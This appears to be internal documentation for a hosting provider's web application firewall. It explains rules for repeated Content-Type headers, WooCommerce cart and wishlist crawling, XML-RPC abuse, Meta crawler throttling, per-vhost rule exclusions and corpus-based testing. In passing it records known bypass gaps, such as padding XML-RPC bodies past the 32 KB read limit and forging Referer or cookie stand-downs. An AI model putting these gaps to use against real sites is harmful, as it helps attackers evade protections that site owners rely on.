- **The evidence line** (`evidence rule=614`) has `tag=` and `rules=`, the rules not asked.
- **Measured before it shipped:** 0 of 16.4 million requests and of 26 million questions about
  a body, on three nodes from 2026-12-21 to 28.
- **On the panel ports it only logs** (2083, 2087, 2096 and their kin; operator, 2026-12-29).
  They challenge a browser that opens the panel (`/`, `/login`, `/cpanel`, `/whm`, `/webmail`),
  whatever the WAF says, and of the WAF they enforce blocks alone (`cfm_panel.lua` 2e). cPanel's
  API, SSO and transfers pass before the WAF is asked (`is_panel_api_or_sso`), so 614
  is about the rest. Such a request goes on, and the edge's error log has it as
  `[cfm_panel_waf] logonly=would_challenge_v2 … rule_id=614`. A block there only once those
  lines show who sends them. The proxy subdomains (`cpanel.`, `whm.`, `webmail.`) on 443
  are the web edge's, where it challenges.

## Rule 613 — `rule_content_type_repeated` (more than one Content-Type line)

`WAF_CT_ANOMALY:CT_REPEATED`, `block` since 2026-12-22, any method, edge 403
only (`HoldAutoblock`, `RULE_613 = 0`). It is the last block rule to run, so
an exploit on the same request keeps its own rule's headline and ban.

HTTP allows one Content-Type. When a request has two, Apache joins them
(`a, b`) before PHP reads them and another reader may take the first or the
last, so the WAF, the body facts and the application can each see a different
kind of body. No browser or HTTP library sends two.

Rule 604 also reports the shape (`CT_NON_STRING`) and only challenges it. A
client holding a clearance cookie passed there: a challenge-tier hit of a family
that is not high-risk is `logonly` after clearance. 604 is unchanged.
For a client that needs two lines, exclude 604 on the vhost: 613 stands down
with it (as it does where 604 is disabled). Excluding 613 alone leaves 604's
challenge. The panel ports read no per-vhost exclude. 613 arms the
`CT_ANOMALY` family, so an operator who sets 604 to `block` also gets its ban
(`RULE_604 = 0` holds it).

Measured before the block (2026-12-22, read only): `cfm.waf.log` of the 8 nodes
from 11-06 (one node from 12-08) held 5 such requests, 4 of them our own tests
and 1 a `POST /` to a server's bare address from a datacenter without a
User-Agent; the panel ports' log (12-16 to 12-22) held none. The log keeps one
line per IP a minute, and clients the WAF skips are not in it (the rule does
not see those either); a request an early block rule ended first is not counted.
Block tier also denies the request on the panel ports.

Not covered: one line holding a comma-joined value (`a, b`), which is what PHP
sees anyway and what the field reader reads.

## Rule 530 — `rule_wc_cart_get_crawl` (WooCommerce add-to-cart crawling)

Family **`WAF_CART_CRAWL`**, `challenge_v2` since 2026-12-15 for the
`NO_REFERER` tag only (below; the other tags `logonly`), a cost signal. WooCommerce adds to the
cart for any `add-to-cart=<id>` request, and listings print that link on every
product. Each crawled request starts a session and writes a cart, uncached,
at 1-3 s of PHP. One day on six nodes (2026-11-17): ~265 000 such GETs, mostly
self-declared crawlers (meta-externalagent, meta-webindexer,
SERankingBacklinksBot, ClaudeBot, Claude-SearchBot); the rest from rotating
residential addresses with a browser UA, one or two each (Imunify360's "GET
add-to-cart flood pattern": 7 082 addresses in two days on earth), which
per-IP counting never sees. ~37 h of backend time a day on mars.

**Matches** a `GET` / `HEAD` with `add-to-cart` in the query (name read as PHP
reads it, case-sensitive) and a value holding a digit. Tags: `CRAWLER` (a
self-declared bot UA); `NO_REFERER` (not a self-declared bot, no Referer, no
Fetch Metadata naming a site); `XSITE` (a browser UA with another site's
Referer, or with no Referer but `Sec-Fetch-Site: cross-site`, a link under a
no-referrer policy such as a webmail's; possibly a person).

**Stands down** for a shopper's click (a same-site Referer, or `Sec-Fetch-Site`
same-origin / same-site) and for a WooCommerce session or WordPress login
cookie, whatever the UA: an in-app browser can carry a crawler token, and a
person's click must never be tagged a crawler's. Same-site = the host or a
name under it, ignoring a leading `www.`, never its parent or a sibling under
a public suffix. The product page's own form POSTs `add-to-cart` in the body
and is out of scope.

**Not covered.** Every input is client-authored: a crawler forging a same-site
Referer or the cookie name is not counted. Acceptable for a cost signal, and
why no tag may key enforcement by itself. Bypass-list crawlers skip the WAF at
Step 0 and are not measured.

**Order.** Runs after every rule but 531, 612 included (its residential clients
are 612's population; ahead of it 530 took their headline and push). Count
530 from the headline and from `also_rule_ids`. **Push window:** the tag stays
in the push key and the window is an hour (`PUSH_COOLDOWN_FAMILY`, logonly
tier only): at ~1 request per IP per minute a 60 s window pushed ~80 k history
rows a day on mars. The burn-in counts clients per hour, not requests.

**The `CRAWLER` redirect (since 2026-11-24).** After the burn-in (~416 000
hits in 96 h on seven nodes, meta-externalagent the top source on every one),
a request tagged `CRAWLER` gets a **301 to the same URL without
`add-to-cart`** (`cfm.lua`, right after the WAF): the shop writes no session
and cart, and the page stays reachable. On 2026-11-24 meta-externalagent
alone made ~27 000 such writes on titan in three hours. The hit is still
logged and pushed as logonly (`X-CFM-Action: cart_crawl_redirect`, `up=cfm_redirect`
in the access log). The redirect:
- only follows a logonly verdict: a stronger hit keeps its own answer;
- never applies behind a trusted proxy (Cloudflare): a CDN cache rule that
  ignores `Cache-Control` could serve it to shoppers on the same URL (the
  anastasiadi.gr incident, CLAUDE.md §6). It carries `Cache-Control:
  no-store` and `Vary: User-Agent` for any other cache. **Residual:** a CDN
  the edge does not trust (Bunny, Fastly, a customer's Varnish) looks like a
  direct client, so a "cache everything, ignore origin headers" rule there
  could still cache the 301. That is the gap analysis's W4 ("never ban a CDN
  node as a client", `docs/imunify360-gap-analysis.md`);
  `wc_cart_crawl_redirect = false` is the switch if it happens;
- answers before Step 3: a crawler the daemon blocks or challenges gets the
  301 first, and the block or challenge on the URL it is sent to;
- strips every field PHP registers as `add-to-cart` (an array form, an
  encoded name) through the same reader that found it, keeps the other
  fields as sent, and sends a path with leading slashes collapsed (`//x/`
  would be another site's URL).

**`NO_REFERER` is challenged (`challenge_v2`, since 2026-12-15).** The
three-day read to 12-15 (7 of 8 nodes, every WooCommerce node): ~320 000
`add-to-cart` GETs from ~216 000 addresses on dozens of shops a node (titan
96 k, orion 71 k, rigel 64 k, mars 39 k, earth 30 k), rotating residential and
proxy networks (Byteplus, Zenlayer, NTT, GTT, RCN, Cox, hundreds more), two
fingerprints carrying most of it. On orion, of 17 020 of their visits in the
client ledger: 96 % one page, 99 % no asset, 99 % no cookie, no Referer,
though 94 % sent Sec-Fetch-Mode (real browsers); none of the 47 714
addresses had ever solved a challenge with input. The tag clamp in
`cfm_waf.lua` keeps everything else at `logonly` whatever the rule's mode:
`CRAWLER` (its 301 follows a logonly verdict), `XSITE` (a link from another
site: an ad, a comparison site, a webmail under a no-referrer policy,
possibly a person) and a named in-app browser's `NO_REFERER` (a link in an
app's post or ad opens with no Referer: TikTok, Google Mobile Ads, Pinterest,
and for 530 also Facebook / Instagram (`FBAN`, `FBAV`, `FB_IAB`,
`Instagram`), LinkedIn, Snapchat, LINE). A shopper browsing the shop is never
tagged (the stand-downs above). **Who pays:** a person opening a direct
`add-to-cart` link with no Referer and no `Sec-Fetch-Site` naming a site,
outside those apps: a "buy now" in a desktop mail client, a typed or
bookmarked link, a link-preview fetcher not on the crawler list, an old
Safari (no Fetch Metadata) on a shop with a no-referrer policy. **Scope of
a hit:** like every WAF challenge tier, the push puts the address (the full
address, not its /64) under challenge on every web host of the node for
`default_ttl_sec` (600 s) and marks it v2 for 15 minutes, so someone else
behind the same address (a CGNAT, a residential exit the farm rents) without
a clearance cookie is challenged there too; a client that already holds
clearance is not. The challenge tier never feeds `waf_security` (no ban).
A farm evades it by forging a stand-down (a same-site Referer or Fetch
Metadata, a cart cookie, an in-app token): it is then logged, never
challenged; the burn-in watches the NO_REFERER share for that.
`rule_wc_cart_get_crawl = "logonly"` (the cfm-admin WAF page or
`cfm_waf_config.lua`) turns it back to measurement. `wc_cart_crawl_redirect = false` in `cfm_waf_config.lua` turns
the redirect off (next edge reload). No family block rule is planned, so
`waf_security` never arms the family.

**meta-externalagent's node cap (since 2026-11-24).** The per-vhost Meta
budgets (10 pages/s, 30 connections per vhost) never bound it: it spreads over
every shop on a node, ~0.4 pages/s each. On 2026-11-24 it sent titan ~530
pages a minute for three hours at ~1.5 s of PHP each (~13 PHP workers, 16% of
the origin's time), and titan and orion hit 100% CPU. The edge confs give it
one budget for the whole node: **2 pages/s, burst 10, 6 connections**, then
429 (in `throttle.log`). Pages only: its images / css / js keep the image
budget. facebookexternalhit, meta-externalads and the in-app browsers (FB_IAB,
the `fbsv.net` forward proxies) never take this key. The rates are in the
confs (`meta_ext_node_rps`, `meta_ext_node_conn`), so a change is a conf
change.

**meta-webindexer takes the same node cap, under its own key (since
2026-11-24).** Meta AI's search indexer was in no Meta budget at all, per
vhost or per node. A read of 7 nodes on 2026-11-23/24 put the origin cost
of each Meta crawler at:

| Crawler | Average concurrent origin requests | Budget |
|---|---|---|
| meta-externalagent | ~21 across the fleet (5.3 on titan, 5.6 on orion) | node cap |
| meta-webindexer | ~8 (2.1 on titan, 1.8 on orion), mostly at night | node cap (new) |
| facebookexternalhit (link previews) | ~3.5 | per vhost |
| meta-externalads (ads) | ~0.45 | per vhost |
| facebookcatalog | ~0 | per vhost |

On titan the Meta crawlers together kept ~8 origin requests busy, against
12–25 for the whole node at a normal hour. meta-webindexer now counts as a
Meta crawler on the per-vhost budgets (`$is_meta_crawler` 2), and on the node
gets 2 pages/s, burst 10, 6 connections of its own: the two crawlers' keys
share the zones, never a budget. Link previews, ads and the catalog keep
their per-vhost budgets only: they are the paid side, and cost little. The
in-app browsers (real users) take no crawler budget at all.

Two things to know:
- **Visibility in Meta AI search.** The indexer's night runs will now meet
  429s, and Meta may crawl less or drop pages that keep answering 429. After
  a deploy, count meta-webindexer's 429s in `throttle.log` (it logs only
  429s) against its requests in the access log, across the fleet for a few
  days. If the share is high, raise its rate.
- **A spoofed UA can starve the real crawler.** Each crawler has one key per
  node, so anyone sending that UA at 2 pages/s or more from any address keeps
  the real crawler at 429 on that node. This was already true of
  meta-externalagent. It is acceptable for a soft throttle; if it matters,
  the fix is a key gated on Meta's ASN (AS32934), not a map change.

## Rule 531 — `rule_wc_wishlist_get_crawl` (wishlist-link crawling)

Family **`WAF_WISHLIST_CRAWL`**, `challenge_v2` for `NO_REFERER` since
2026-12-29, `logonly` for `CRAWLER`, `XSITE` and an in-app browser, as 530. Rule
530's crawl on the wishlist link: a `GET` / `HEAD` with `add_to_wishlist=<id>`
in the query (YITH WooCommerce Wishlist prints it on every product). Each
request runs the shop, uncached unless the micro tier is armed. It is 530's detector on another field: the
same tags (`CRAWLER` / `NO_REFERER` / `XSITE`), the same stand-downs (a
same-site Referer or `Sec-Fetch-Site`, a WooCommerce session or login
cookie), the same hourly push window and the same limits.

- **Next to 530.** A link that carries both fields is 530's and is counted
  once. 531 takes it when 530 is disabled, excluded on the vhost, or did not
  tag it.
- **No redirect** for `CRAWLER` (530's 301 never follows a 531 hit). On a link
  with both fields 530's 301 drops only `add-to-cart`, so a crawler that
  follows it arrives again as a 531 `CRAWLER`.
- **Serves as without it.** Alone (or with 337), a logonly 531 hit leaves the
  micro cache open, unlike 530's (`cfm.lua` `identity_only`).
- **Why.** In the first 10-15 minutes of 2026-12-26 on the 7 WooCommerce nodes, of
  the GETs with a browser UA ~98 % of the `add-to-cart` ones were challenged
  and ~68 % of the `add_to_wishlist` ones reached the shop.
  polykarpos-bio.gr (virgo) took 13,387 of them from 7,457 addresses in under
  eight hours and answered ~6,800 requests with 508 (its resource limit), more
  than a third of its other browser requests among them; a traffic rule on
  `/*?add_to_wishlist` (`challenge_v2`) holds it until 2027-01-01.
- **What the burn-in said.** ~452,500 hits in three days on the 8 nodes; on the
  three where clients could be read, no GR/CY visitor among them
  (`docs/waf-rules-ledger.md`). To watch now: a shopper whose browser sends no
  Referer solves one challenge, and a cleared client's hit, converted to
  logonly, takes its page out of the micro cache (as 530's does).
- **What a hit counts.** One address per tag, hour and node, not requests and
  not hosts: an address on two shops within the hour is logged on the first.
  Count 531 from the headline and from `also_rule_ids` (612 owns the headline
  when both match, the tag is then lost, and a 612 push within the hour
  swallows it). Never subtract the hits from the access log's total to get
  the people: the units differ.
- Like 530 it is a cost signal on client-authored inputs: never a block rule,
  never armed for `waf_security`.

## XML-RPC rules (510-512) and the Jetpack carve-out

Family `WAF_AUTH_BURST`, all `block`: 510 `system.multicall`, 511
`pingback.ping`, 512 a POST rate (6 a minute per client across the server's
vhosts; an IPv6 client is its /64, `docs/edge-ipv6.md`).

**510 / 511 read method names as WordPress's IXR_Message does**
(`det.xmlrpc_method_names`, one linear pass over IXR's parser events, after
dropping one `<?xml…?>` from the first 100 bytes). Every name is checked (IXR
calls the last), so entities, CDATA, comments and padding read as WordPress
reads them. The body-wide match on the first 2 KB stays (a multicall's calls
are strings in its params).

**Padding.** The edge reads 32 KB (`waf_body_max_len`). A call cut there whose
last visible method name is none, or not one of the big-body calls
(`wp.uploadFile`, `metaWeblog.newMediaObject`, new / edit post, page or
comment), was padded: 510 reports it at `logonly`
(`AUTH_WP_XMLRPC_HIDDEN_METHOD`, burn-in before it blocks; clients write the
name in the first hundred bytes or so). Those logonly 510 hits never feed
autoblock; 512 still counts the POSTs. **Not covered:** a decoy that *is* a
big call (`wp.uploadFile` up front, `system.multicall` past the cut) reads as
the big call, and only 512 applies; closing it needs the body past the cut,
which the edge does not keep.

**511 blocks but does not ban** (`HoldAutoblock`, `RULE_511 = 0`): WordPress
sends `pingback.ping` itself (UA `The Incutio XML-RPC PHP Library --
WordPress/x`) when a post links to our sites, and the ban hit the sender's
shared hosting server, every port. A UA carve-out was rejected (a one-line
spoof; `ALLOW_UA_CONTAINS` exempts every family). The block is recorded after
every armed block rule (`st.xmlrpc_pingback`), so a pingback carrying an armed
payload (329) is banned by that rule. A real pingback (last `methodName` is
`pingback.ping`, body seen whole) that 511 stops never counts toward 512 and
leaves a 10 s IP decision (`block_ttl_sec`), not 30 min; anything else still
counts. Decision record: `docs/waf-autoblock-design.md`.

**Jetpack.** 510-512 and 501 skip Jetpack's own traffic
(`is_known_legit_xmlrpc`): a Jetpack marker (`?for=jetpack`, a Jetpack /
WordPress.com UA, the word in the body) **from a Jetpack network**, the ranges
in `https://jetpack.com/ips-v4.txt` (eight IPv4 ranges, read 2026-10-09). A
marker alone is not enough (any client can add one). If Jetpack changes its
ranges, set them in `cfm_waf_config.lua`:

```lua
xmlrpc_jetpack_nets = { "192.0.64.0/18", "195.234.108.0/22", "..." },
```

This is the one place the ranges are hard-coded: the traffic-rules xmlrpc
lockdown preset (`rules-model.js`) takes them as operator input on purpose,
since an allow rule there opens the whole path.

**Counters.** The burst counters (501, 502's repeated HEAD, 512) are one
atomic `cfm_shdict.incr` per window. A window under 1 s counts as 1 s, and the
first hit only opens the window (a threshold of 1 still needs a second hit).

## Per-vhost rule exclusions

Operators can suppress specific WAF rules on specific hosts/paths without disabling the whole WAF for that scope. This solves the canonical "scraper triggers `WAF_PROXY_HDR` on one site" pattern (2026-05: a distributed scraper from AS200373 / 3xK Tech sent malformed `X-Forwarded-For` values to one shop, vitolighting.com, and made a third of the fleet's WAF events) — keep the rest of the ruleset hot, drop just the noisy rule on the affected host.

### Data model

`internal/webdetector/exclude_store.go`'s `excludeEntry` carries an optional `RuleIDs []int`:

| Entry shape | Meaning |
|---|---|
| `RuleIDs == nil` | **Whole-WAF skip.** All WAF rules suppressed for this host/path. The legacy "WAF off for this vhost" case. |
| `RuleIDs == []int{}` (zero length but non-nil) | Stored as `nil` by `normalizeRuleIDs`; never round-trips as empty. |
| `RuleIDs == [101, 320, …]` | **Rule-scoped skip.** Only the listed `waf_rule_id`s are suppressed; everything else still fires. |

Whole-WAF wins on collision. Two rule-scoped entries on the same host/path get merged via `MatchWAFRules` (sorted, deduplicated union).

### CLI

```
cfm webtop waf exclude list
cfm webtop waf exclude add    <value> [--type host|path] [--rule N|Nxx|N-M ...] [--scope host ...]
cfm webtop waf exclude remove <value> [--type host|path] [--rule N|Nxx|N-M ...] [--scope host ...]
```

`<value>` is matched at a domain/path **boundary** (not a raw substring), or
as a glob when it contains any of `* ? [ ]`. For `--type host` a literal is the
exact host or a dot-boundary subdomain suffix (`shop.gr` matches `shop.gr` and
`www.shop.gr`, never `myshop.gr` / `shop.gr.evil.com`); for `--type path` it is
the exact path or a path-segment prefix (`/admin` matches `/admin` and
`/admin/x`, never `/administrator`). `--type host` matches against the request
host; `--type path` matches against the request path. `--type` defaults to
`host`.
Each entry is single-axis on its `--type` — host **or** path — but `--scope`
adds an independent host filter on top, so you can pin a path exclusion to one
vhost without a unique path string (or a glob like `*/plexusnet/*`).

Omitting `--rule` creates a **whole-WAF** entry (legacy "WAF off for this
scope"). Pass `--rule` one or more times to create a **rule-scoped** entry
that suppresses only the listed `waf_rule_id`s.

`--scope <host>` (repeatable / comma-separated) restricts the entry to
specific vhosts — the third axis that lets you express the exact intersection
"rule N, on path P, for vhost H" (e.g. suppress rule 402 on
`/wp-admin/admin-ajax.php` for one migrating site only). Omitting it leaves the
entry admin-global (all vhosts), as before. **Admin-only in effect:** a scoped
(cPanel) token is always pinned to its own vhost set server-side, so a
`--scope`/`scope_hosts` value from a scoped caller is ignored — it can never
widen or redirect an exclude to another tenant's vhost. Because the qualifier
can only *add* a host filter, it never broadens an exclude.

A scope host is matched more narrowly than a `--type host` value: a literal is
that host and its `www.` alias only (`--scope shop.gr` takes `www.shop.gr`,
not `shop.shop.gr`; cPanel lists a domain without its `www.` name, and a
tenant's exclude written before 2026-11-19 holds only the bare domain), and one
containing `* ? [ ]` is an anchored glob with no alias (`*.shop.gr` takes every
sub-host, not `shop.gr` itself). A scope whose every
host is an unusable glob (`shop[a`, a trailing `\`) takes no host; it does not
fall back to "every vhost". The in-path WAF (`cfm_waf_excl.lua`) and the Go
matcher apply the same rules, and both run
`scripts/tests/fixtures/waf_exclude_scope.txt`. Until the release whose
CHANGELOG says "the in-path WAF honours an exclude's `scope_hosts`", the edge
ignored them: a scoped path exclude applied on that path of every vhost, and a
scoped host exclude on every sub-host its value covers.

Rule-ID spec accepts:

- Bare ID: `--rule 320`
- Wildcard: `--rule 3xx` → expanded to 300-399 at parse time
- Range: `--rule 310-317`
- List: `--rule 320,3xx,605` (deduped)
- Repeat: `--rule 201 --rule 605` (merged)
- A CVE rule (10000+): its own id only, one the registry knows (`--rule 10033`);
  no range or group reaches that band. Operator only: a site owner's exclude
  of a `WAF_CVE` rule is refused.

### For some clients only: country, ASN

```
cfm webtop waf exclude add /api/import/ --type path --rule 402 --scope shop.gr --asn AS15169
cfm webtop waf exclude add shop.gr --rule 201 --country GR,CY
```

`--country` / `--asn` (API `country_in` / `asn_in`, the "from" box on the
Exceptions page) let the listed rules pass only for clients of these countries
or networks. Any value of a list matches; an entry with both lists needs both.
At most 64 values each. The reading is `exclude_client.go`
(`excludeEntry.coversClient`) and, at the edge, `cfm_waf_excl.lua`
(`row_client`); both run `scripts/tests/fixtures/waf_exclude_client.txt`.

A country or an ASN holds good and bad clients alike, so such an entry
(decided 2026-12-24):

- names its rules, each one the registry knows (no `4xx` or range that covers
  a missing id): it never switches the whole WAF off;
- never names a `WAF_CVE` or `WAF_WEBSHELL` rule, or 614;
- names a real host name (or `*.<domain>`; not an address) or a path below the
  root;
- is the operator's only: a scoped token gets `403` and does not see it.

**What the edge does not know matches nothing, so the rule runs.** The country
and the ASN are known there only where cfm-edge's own table decides (`cfm edge
geo native on`, the default); an add on another node answers with a `note`
saying so.

**It is the WAF's exclude only.** The same client can still be challenged by
another part of CFM: in the test on rigel (2026-12-25) the excluded client sent
five requests without a User-Agent and got `CHALLENGE_NO_UA`. That needs a
challenge exclude. To try an exclude, first see the rule fire without it: 201
scores a missing `Accept` and `Referer` on a POST, not on a plain GET.

Remove such an entry with the same `--country` / `--asn`; without them the
command means the entry on every client.

**Older versions never widen it.** In the API send its type as `client-host` /
`client-path` (add and remove): an older daemon refuses that, where it would
ignore the two lists and mean every client. On disk its type is `client-host` /
`client-path`, which an older cfm drops (after a downgrade the entry is gone at
that cfm's next save: add it again). The daemon gives it to the edge only when
the Lua asks with `/nginx/waf/excludes?client=1`, and the Lua keeps its
snapshot under keys an older worker does not read (`wxsnap4_ts`).

### Worked example — desktop-client false positive

A Greek clinical-software vendor's desktop activator phones home from many
residential IPs without sending `User-Agent`, `Accept`, or `Referer`. It
trips `rule_bad_ua` (`waf_rule_id=201`, reason `WAF_BAD_UA:UA_EMPTY+NO_ACCEPT+NO_REFERER:score=4`)
on every check-in. The traffic is legit; the rule is doing exactly what it
should for everyone *else*.

Right answer — narrow path-scoped exclusion of just rule 201:

```
cfm webtop waf exclude add /plexusnet/updates_v4/plexus4activator.php --type path --rule 201
```

Now `rule_bad_ua` keeps firing on every other URL on every other vhost, the
activator URL stops being challenged, and the rest of the WAF still inspects
the request (SQLi, RCE, upload rules, etc. all still apply). Confirm with:

The same activator posts `multipart/form-data` with no boundary, which rule
10033 blocks (`NO_BOUNDARY`) since 2026-12-14, so its node carries a second
entry for that rule, pinned to the vendor's vhost:

```
cfm webtop waf exclude add /plexusnet/updates_v4/plexus4activator.php --type path --rule 10033 --scope iqdevelopment.gr
```

```
cfm webtop waf exclude list
```

Wrong answers, for reference:
- `cfm webtop waf exclude add www.iqdevelopment.gr --type host` — disables the **entire WAF** for that vhost. Way too broad.
- `rule_bad_ua = "disabled"` in `cfm_waf_config.lua` — turns rule 201 off for every vhost. Worse.
- Editing the Lua detector — rule 201's bot signal is correct in general; the fix is operator-side configuration.

### API

```
GET  /api/v1/waf/exclude/list
POST /api/v1/waf/exclude/add?type=host&value=example.com[&rule_ids=320,3xx,310-317][&scope_hosts=a.com,b.com][&ttl=24h]
POST /api/v1/waf/exclude/add?type=client-host&value=example.com&rule_ids=320&country_in=GR,CY&asn_in=15169
POST /api/v1/waf/exclude/remove?type=path&value=/plexusnet/&rule_ids=201[&scope_hosts=a.com]
```

`ttl` (optional for the operator; `24h`, `90m`, `7d`) makes the entry expire:
it stops matching at that time (the daemon and the edge both check) and is
deleted from the store by the next list read. An add on an entry that already
expires renews it; an add never turns a permanent entry into an expiring one
or back. The list returns `expires_unix` for such an entry.

`rule_ids` is a CSV string in the same spec format as `--rule`. Empty / missing → whole-WAF entry.

`scope_hosts` is a CSV of vhosts to scope the entry to (the API form of
`--scope`). It is honoured only for an admin token; for a scoped token the
effective scope is always the token's own vhost set, so a `scope_hosts` value
from a scoped caller is ignored (it can never widen or redirect the entry).
Empty / missing → admin-global (all vhosts). To remove a scope-qualified
entry, echo the same `scope_hosts` (the list response returns each entry's
`scope_hosts`, so the UI/CLI can round-trip it) — the entry is keyed by its
`(type, value, scope_hosts, rule_ids, country_in, asn_in)` tuple.

`GET /api/v1/waf/exclude/list` returns each entry's `rule_ids` (sorted, deduped) and `scope_hosts` (sorted, deduped) when set; either field is omitted otherwise.

### What a site owner (scoped cPanel token) may write

Decided 2026-11-25; enforced in `scopedWAFExcludeAdd`
(`internal/webdetector/waf_exclude_tenant.go`), never only in the UI. Every
write and remove is logged, written to the site's history
(`waf_exclude_change`) and sent to the notifier (`tenant_waf_exclude`), so
the operator hears of each one.

| Write | Request | Rules |
|---|---|---|
| The site's WAF switch (Vhost controls) | `type=host&value=<own vhost>` | Stored with `keep_critical`: the `WAF_CVE` and `WAF_WEBSHELL` families **keep running** on that site. No expiry. |
| One rule on its site | `type=host&value=<own vhost>&rule_ids=<id>&ttl=` | Exactly one rule id (no list, range or `Nxx`); not a rule of the two kept families (`403`); `ttl` required, 1h to 7d; the vhost must be one the token names itself, not a name a glob of its scope only matches (`403`). |
| One rule on a path of its site | `type=path&value=/path&rule_ids=<id>&ttl=[&scope_hosts=]` | The same, and: a literal path below the site root (no `* ? [ ]`, no `..`); pinned to the token's LITERAL vhosts, `scope_hosts` may only narrow them. |

A path exclude without a rule, a rule exclude without an expiry, and anything
on another account's vhost are refused. One account's sites hold at most 40
live rule excludes and 200 entries in all, the switches included
(`scopedWAFRuleExcludeMax`, `scopedWAFEntryMax`, `429` beyond). Renewing an
entry is always allowed; the same path and rule with another `scope_hosts`
subset is another entry. An add that would move an entry's expiry by less
than an hour changes nothing and notifies nobody. A path value is at most 255
bytes with no control character; a host value is a host name.

On a site whose owner switched the WAF off, the edge still reads the request
(body included) and ClamAV upload scanning follows the site's own Clam
switch; before, both were skipped with the WAF. The counting rules (wp-login
probe, XML-RPC POST burst, auth burst) do not count there at all: their
counters are per client, not per site. A scoped list shows the host entries
on its vhosts and the path entries a scoped token wrote (`by: "scoped"`); an
exclude the operator narrowed to the tenant's site stays the operator's to
see and remove. A scoped remove of a path entry takes the caller's hosts out
of the scoped-written entries on that path and rule.

**The kept families are one list in three places** — Go
`wafTenantKeptFamilies`, Lua `cfm_waf.WAF_TENANT_KEPT_REASONS`, the page
model's `TENANT_KEPT_FAMILIES` — kept equal by
`TestWAFTenantKeptFamilies_LuaParity`. At the edge a `keep_critical` whole-WAF
entry does not skip the WAF: `skip_for` returns `critical_only`, the WAF runs,
and `record()` keeps only the hits of those families
(`cfm_waf_tenant_switch_test.lua`). An operator's whole-WAF exclude on the
same host still switches everything off. An edge Lua older than the field
treats the entry as a plain whole-WAF exclude (the old behaviour), so a node
gets the new guarantee once its edge runs the new Lua. Whole-WAF entries a
scoped token wrote before this release have no `keep_critical` and stay plain
until the owner switches the WAF back on and off.

### Lua wiring

cfm.lua's `waf_skip_for(host, path, client)` returns one of:

```
nil                      -- no exclusion
{whole = true}           -- skip whole WAF
{rule_ids = {[101]=true, [320]=true, …}}  -- skip these specific rules
```

The Lua-side WAF (`cfm_waf.lua` `_M.check`) reads `ctx.skip_rule_ids` (a set keyed by integer rule_id) and passes it to `record()`. Each rule fire that has a `skip_rule_ids` match returns the same shape as a no-hit (`severity = 0`), so it never leaks into severity, hits[], or the engine's strongest-action selection.

cfm.lua's vhost-controls panel still shows the "WAF on/off for this host" toggle, but only counts whole-WAF entries — rule-scoped entries are filtered out so they don't change the toggle state.

### Tests

`scripts/tests/cfm_waf_severity_test.lua` covers `ctx.skip_rule_ids` end-to-end. `internal/webdetector/exclude_store_test.go` covers the matching layer. `internal/webdetector/exclude_rule_ids_test.go` covers the rule-ID-spec parser.

---

## Labelled corpus (BlazeHTTP)

Hit-rates (next section) say how often a rule fires on real traffic; they
cannot say what the WAF **misses**, and a "noisy" rule may be catching real
attacks. A labelled corpus answers both, before a change ships:

```bash
make waf-corpus                                   # fetch + run, print the report
make waf-corpus ARGS="--out /tmp/before.tsv"      # keep per-sample results
# … change a rule …
make waf-corpus ARGS="--out /tmp/after.tsv --baseline /tmp/before.tsv"
```

`scripts/waf_corpus/blazehttp.sh` fetches [BlazeHTTP](https://github.com/chaitin/blazehttp)
at a pinned commit into `~/.cache/cfm/` (~33 k benign `.white` and ~650 attack
`.black` raw-HTTP samples) and runs `scripts/waf_corpus/run.lua` on it. It is
GPL-3.0: run it, never vendor its samples or code into this repo. Bumping the
pinned commit changes the corpus, so `--out` files from before are no longer
comparable.

**What it measures.** The engine, `cfm_waf.check()`, under LuaJIT with the
shipped rule modes (plus `configs/lua/cfm_waf_config.lua`), given what the edge
would hand it: `ngx.var.uri` emulated (percent-decoded, slashes merged, dot
segments resolved; a bad `%`-escape, an escaped NUL or a path above the root is
nginx's 400 and reported as such), lowercased header names with repeats as a
list, header names nginx drops by default (`_` and other invalid characters)
dropped, Content-Length as BlazeHTTP sends it (the body's length, or no header
without a body), every POST/PUT/PATCH body given to the WAF up to
`waf_body_max_len`. Each sample is a different client with a fresh shared dict,
so the per-IP counting rules (501, 512) cannot fire. The `Host` header, and the
host the WAF is told about, are `waf-corpus.example` (`--keep-host` uses the
sample's): the corpus's attacks name an IP literal and its benign samples a
hostname, so rule 602 would otherwise "detect" the layout (32.0% → 85.7%). **The rules
without a Lua are not run** (since 2026-12-29 those on the path, the headers and the query, 38 of them),
as cfm-edge's engine is not there: the report names them, and an attack that only they stop counts as
missed. So a detection rate from here says nothing of the edge's any more, and is no number to
hold against one from before. A
request with an absolute-form target (`GET http://host/…`) takes its host
from the target, as nginx does. A file that is not an HTTP/1.x request is
`parse_error`; leading empty lines are skipped, as nginx skips them.

**What it does not model** (`cfm.lua` is not run): the bypass lists, per-vhost
exclusions, clearance, traffic rules, IP / vhost decisions, and the body read
gate. On the edge a body reaches the WAF when its Content-Type is inspectable
(none, urlencoded, json, multipart, xml, `text/*`) or the path is on `cfm.lua`'s
dynamic-endpoint list. The report tags each benign enforcing hit that needs the
body: `ct` (read on any path) or `list` (read only on a listed path).

**Outcome** per sample: `block`, `challenge`, `challenge_v2`, `logonly`, `clean`,
`nginx_400`, `parse_error`, `error` (the WAF raised). "Detected" is an
enforcing outcome (block or a challenge tier); the report also gives
block-only and any-incl.-logonly rows. Rates are over the samples the WAF
saw: `nginx_400` and `parse_error` have their own rows and are neither a
detection nor a miss. When a hit is tagged as needing the body, the recheck
ran the request without its body and without its Content-Length. The per-rule table counts every hit of a sample, not
only the headline, so a rule that only fires behind a stronger one shows.

### Baseline — 2026-11-18, BlazeHTTP `afc88a94`

Over the samples the WAF saw: 657 of the 658 attacks (one is nginx's 400)
and all 33 219 benign ones.

| | attack (657) | benign (33 219) |
|---|---|---|
| block | 112 (17.0%) | 2 (0.01%) |
| block + challenge tiers | 210 (32.0%) | 199 (0.60%) |
| any, incl. logonly | 214 (32.6%) | 204 (0.61%) |

- **False positives** are almost all rule 601 (`rule_ctrl_chars`,
  challenge_v2): 178 of 199, all analytics / telemetry POST bodies carrying
  binary or compressed bytes, which the edge reads: 113 declared `text/plain`,
  36 sent no Content-Type, 28 `application/x-www-form-urlencoded`, 1
  `application/json`. A fix keyed on "no Content-Type" would clear only the
  36. None of it shows on the fleet: over the 7 days to 2026-11-18, 601 hit
  56 times on the 8 edge nodes, and only 9 of those were a visitor's request
  (FP case 13; the beacons above are Chinese analytics our tenants do not
  run). So 601's logic was not changed for the corpus: the fleet, not the
  corpus, decides a rule change. Then 302 (`rule_xss`) 17. The two block FPs are arguable
